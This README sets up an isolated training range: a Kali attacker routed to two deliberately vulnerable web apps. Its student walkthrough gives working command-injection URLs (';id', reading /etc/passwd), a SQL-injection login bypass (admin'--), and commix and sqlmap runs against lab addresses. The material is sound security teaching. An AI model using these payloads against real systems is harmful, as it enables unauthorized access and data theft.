# Attack Range — a routed, isolated two-network exploitation lab

A Kali attacker on one isolated segment routes, through a **forwarding gateway
pod**, to two deliberately vulnerable web apps on a second isolated segment —
one running as a **VM pod**, one as a **container pod**. The whole range is
sealed from the Internet. A student uses Kali to exploit both targets.

```
  attacker 10.90.0.0/24                 targets 10.91.0.0/24   (both egress-denied)
  ┌───────────────┐    ┌─────────────────────┐    ┌──────────────────────────────┐
  │ kali           │    │ router (forwarding)  │    │ web-cmdi  (VM)      :8080     │
  │ 10.90.0.10     ├────┤ 10.90.0.2 / 10.91.0.2├────┤ 10.91.0.11  cmd injection    │
  │ (container)    │    │ (container)          │    │ web-sqli  (container) :8081   │
  └───────────────┘    └─────────────────────┘    │ 10.91.0.12  SQL injection    │
                                                    └──────────────────────────────┘
```

| Pod | Kind | Vulnerability | Port |
|---|---|---|---|
| `kali` | container | attacker (curl / sqlmap / commix / nmap) | — |
| `router` | container | forwarding gateway between the segments | — |
| `web-cmdi` | **VM** | OS command injection (CWE-78) | 8080 |
| `web-sqli` | container | SQL injection auth bypass (CWE-89) | 8081 |

The two web vulns come from catalog modules (`cmd-injection`, `sqli-login`) in
[crs-app-repo](https://github.com/legiangthanh/crs-app-repo); they are installed
into the target pods at deploy time by the baked-in `crs-podagent`.

## Prerequisites

1. An Incus host (KVM for the VM pod; nested virt is fine).
2. The three custom images, built once with
   [`scripts/bake-images.sh`](scripts/bake-images.sh) (needs a
   [cyber-range-studio](https://github.com/legiangthanh/cyber-range-studio)
   checkout to build `crs-podagent`):
   ```bash
   CRS_SRC=/path/to/cyber-range-studio bash labs/attack-range/scripts/bake-images.sh
   ```
   → `local:crs-vuln-deb`, `local:crs-vuln-vm`, `local:kali-attacker`
3. A controller started with the vuln **module repo**:
   ```bash
   sudo crs up --listen 127.0.0.1:8090 --provider incus --data-dir ~/crs-data \
     --module-repo  https://github.com/legiangthanh/crs-app-repo@v1 \
     --module-index https://raw.githubusercontent.com/legiangthanh/crs-app-repo/v1/index.json \
     --lab-repo     https://github.com/legiangthanh/crs-lab-repo@main
   ```

## Deploy

Static (the committed topology, fixed CIDRs):
```bash
crs lab create labs/attack-range/1.0.0/lab.yaml --name attack-range --controller http://127.0.0.1:8090
```

Or portable, with CIDRs chosen to avoid the host's real networks:
```bash
CRS_URL=http://127.0.0.1:8090 bash labs/attack-range/scripts/deploy.sh
```

Watch it converge (the VM target takes ~15–30 s longer than the containers to
boot, install its module, and apply its route):
```bash
crs lab status attack-range --controller http://127.0.0.1:8090
```

## Student walkthrough

Open the attacker shell:
```bash
incus exec "$(incus list -c n -f csv | grep -- -kali)" -- bash
```

**Recon** (the route to the target network is already set by the lab):
```bash
ip route                              # 10.91.0.0/24 via 10.90.0.2
nmap -sV 10.91.0.11 10.91.0.12
```

**Target 1 — OS command injection (VM), `10.91.0.11:8080`:**
```bash
curl "http://10.91.0.11:8080/?host=127.0.0.1;id"        # -> uid=0(root)
curl "http://10.91.0.11:8080/?host=127.0.0.1;cat%20/etc/passwd"
commix --url "http://10.91.0.11:8080/?host=127.0.0.1"
```

**Target 2 — SQL injection auth bypass (container), `10.91.0.12:8081`:**
```bash
curl "http://10.91.0.12:8081/login?user=admin'--&pass=anything"   # -> Welcome, admin!
sqlmap -u "http://10.91.0.12:8081/login?user=admin&pass=x" -p user --batch
```

## Notes

- **Setup scripts must be idempotent.** CRS re-runs a pod's setup on a controller
  restart, so the routes use `ip route replace` / `ip addr replace`, not `add`.
- **Isolation holds** — the targets cannot reach the Internet; the router only
  bridges the two lab segments.
